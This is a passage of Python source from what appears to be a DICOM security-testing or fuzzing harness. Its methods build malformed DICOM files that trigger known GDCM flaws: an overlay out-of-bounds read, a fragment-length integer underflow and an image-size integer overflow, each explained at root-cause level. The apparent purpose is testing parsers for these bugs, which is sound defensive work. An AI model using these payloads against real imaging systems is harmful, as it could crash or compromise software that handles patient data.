            Element(0x0028, 0x0010, 'US', 8),                # Rows
            Element(0x0028, 0x0011, 'US', 8),                # Columns
            Element(0x0028, 0x0100, 'US', 16),               # BitsAllocated
            Element(0x0028, 0x0101, 'US', 12),               # BitsStored
            Element(0x0028, 0x0102, 'US', 11),               # HighBit
            Element(0x0028, 0x0103, 'US', 0),
            # Overlay group: dims far larger than the 8×8 pixel buffer.
            Element(0x6000, 0x0010, 'US', 0x4000),           # Overlay Rows
            Element(0x6000, 0x0011, 'US', 0x4000),           # Overlay Columns
            Element(0x6000, 0x0040, 'CS', 'G'),              # Overlay Type
            Element(0x6000, 0x0100, 'US', 1),                # Overlay Bits Allocated
            Element(0x6000, 0x0102, 'US', 12),               # Overlay Bit Position
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 128),
        ]
        return [AttackResult(
            name='cve_2025_52582_01_overlay_dims_exceed_pixeldata',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Overlay-in-pixel-data declares 16384×16384 over a 128-'
                        'byte Pixel Data buffer',
            expected_behavior='Overlay extraction must bound by the actual Pixel '
                              'Data length',
            metadata={'cve': 'CVE-2025-52582', 'library': 'GDCM',
                      'bug_class': 'oob-read',
                      'target_func': 'Overlay::GrabOverlayFromPixelData',
                      'target_field': '(6000,0010/0011) Overlay Rows/Columns'}
        )]

    @staticmethod
    def cve_2025_11266_gdcm_encapsulated_fragment_underflow() -> List[AttackResult]:
        """
        CVE-2025-11266 (CISA ICSMA-25-345-01 / CERT/CC VU#591834.1, GDCM commit
        ``5829c95c8ac3afa9a3a3413675e948959c28a789``): unsigned integer
        underflow in ``gdcm::SequenceOfFragments::ReadValue``
        (``gdcmSequenceOfFragments.h`` line 237, GDCM <= 3.0.24; fixed 3.2.2).

        When reading encapsulated ``(7FE0,0010)`` fragments, if a fragment item
        throws in ``Fragment::Read`` because its tag is not ``(FFFE,E000)`` or
        ``(FFFE,E0DD)``, the ``catch (Exception&)`` LEICA/WSI recovery branch
        checks ``(frag.GetTag().GetGroup() & 0x00ff) == 0x00e0 &&
        (frag.GetTag().GetElement() & 0xff00) == 0x0000`` and strips 3 bytes
        from the preceding fragment via ``bv->GetLength() - 3`` without checking
        ``bv->GetLength() >= 3``. A preceding 2-byte fragment (``VL = 2``)
        underflows ``2 - 3`` to ``0xFFFFFFFF``, indexing ``a[0xFFFFFFFF]`` and
        calling ``SetByteValue(bv->GetPointer(), 0xFFFFFFFF)``.
        """
        JPEG_BASELINE = '1.2.840.10008.1.2.4.50'
        # Empty Basic Offset Table (FFFE,E000) len=0 + 2-byte fragment (FFFE,E000)
        # len=2 ('\xff\xd8') + malformed fragment tag (00E0,0001) len=4 that
        # triggers the LEICA/WSI #3 catch branch on the preceding 2-byte fragment,
        # closed by Sequence Delimitation Item (FFFE,E0DD) len=0.
        encap = (
            struct.pack('<HHI', 0xFFFE, 0xE000, 0)
            + struct.pack('<HHI', 0xFFFE, 0xE000, 2) + b'\xFF\xD8'
            + struct.pack('<HHI', 0x00E0, 0x0001, 4) + b'\xFE\xFF\x00\xE0'
            + struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)
        )
        pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                 value=encap, length=0xFFFFFFFF)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 64),
            Element(0x0028, 0x0011, 'US', 64),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            pixel_elem,
        ]
        return [AttackResult(
            name='cve_2025_11266_01_bot_offset_underflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), JPEG_BASELINE),
            description='Encapsulated Pixel Data with a 2-byte fragment followed '
                        'by tag (00E0,0001), underflowing bv->GetLength() - 3 '
                        '(2 - 3 = 0xFFFFFFFF) in SequenceOfFragments::ReadValue',
            expected_behavior='SequenceOfFragments::ReadValue must verify '
                              'bv->GetLength() >= 3 before subtracting 3',
            metadata={'cve': 'CVE-2025-11266', 'library': 'GDCM',
                      'advisory': 'ICSMA-25-345-01',
                      'bug_class': 'integer-underflow',
                      'target_func': 'gdcm::SequenceOfFragments::ReadValue',
                      'target_field': 'encapsulated Pixel Data fragment length < 3 + (00E0,00xx) tag'}
        )]

    @staticmethod
    def cve_2015_8396_gdcm_imageregionreader_int_overflow() -> List[AttackResult]:
        """
        CVE-2015-8396: integer overflow in GDCM
        ``ImageRegionReader::ReadIntoBuffer`` (fixed in GDCM 2.6.2).

        The buffer size is computed from the image geometry; geometry whose
        product overflows 32-bit arithmetic yields an undersized allocation that
        is then overrun. Set Rows × Columns × SamplesPerPixel × BitsAllocated/8
        to wrap past 2^32.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        elems = [
            Element(0x0028, 0x0002, 'US', 3),                # SamplesPerPixel = 3
            Element(0x0028, 0x0004, 'CS', 'RGB'),
            Element(0x0028, 0x0010, 'US', 0xFFFF),           # Rows
            Element(0x0028, 0x0011, 'US', 0xFFFF),           # Columns
            Element(0x0028, 0x0100, 'US', 16),               # BitsAllocated
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        return [AttackResult(
            name='cve_2015_8396_01_geometry_size_overflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='65535×65535×3×2 byte geometry overflows 32-bit size '
                        'arithmetic',
            expected_behavior='Buffer sizing must use overflow-checked arithmetic',
            metadata={'cve': 'CVE-2015-8396', 'library': 'GDCM',
                      'bug_class': 'integer-overflow',
                      'target_func': 'ImageRegionReader::ReadIntoBuffer',
                      'target_field': '(0028,0010/0011) Rows/Columns'}
        )]
